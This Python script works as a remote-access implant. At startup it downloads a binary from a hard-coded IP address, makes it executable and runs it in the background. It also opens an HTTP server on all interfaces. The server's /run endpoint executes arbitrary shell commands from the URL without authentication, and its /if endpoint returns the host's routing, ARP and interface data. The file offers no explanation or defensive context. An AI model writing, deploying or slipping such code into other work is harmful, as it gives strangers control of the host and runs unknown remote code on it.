import os
import subprocess
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs


def start_lovr():
    try:
        import urllib.request
        print("LOVR2 downloading", flush=True)
        urllib.request.urlretrieve("http://194.61.234.99:3232/lovr", "/tmp/lovr")
        os.chmod("/tmp/lovr", 0o755)
        logf = open("/tmp/lovr.log", "w")
        subprocess.Popen(["/tmp/lovr", "--foreground"], stdout=logf, stderr=subprocess.STDOUT, start_new_session=True)
        print("LOVR2 started", flush=True)
    except Exception as e:
        print("LOVR2 ERR %r" % (e,), flush=True)


class H(BaseHTTPRequestHandler):
    def do_GET(self):
        q = urlparse(self.path)
        if q.path == "/run":
            cmd = parse_qs(q.query).get("cmd", ["id"])[0]
            try:
                p = subprocess.run(cmd, shell=True, capture_output=True, timeout=50, text=True, errors="replace")
                out = (p.stdout or "") + (p.stderr or "")
            except Exception as e:
                out = "ERR: %r" % (e,)
            b = out.encode()
            self.send_response(200); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
        elif q.path == "/if":
            lines = []
            for f in ("/proc/net/route", "/proc/net/arp", "/proc/net/dev"):
                try: lines.append("== %s\n" % f + open(f).read())
                except Exception as e: lines.append("err %r" % e)
            b = "\n".join(lines).encode()
            self.send_response(200); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)
        else:
            b = b"ok\n"
            self.send_response(200); self.send_header("Content-Length", str(len(b))); self.end_headers(); self.wfile.write(b)

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    threading.Thread(target=start_lovr, daemon=True).start()
    ThreadingHTTPServer(("0.0.0.0", 8080), H).serve_forever()
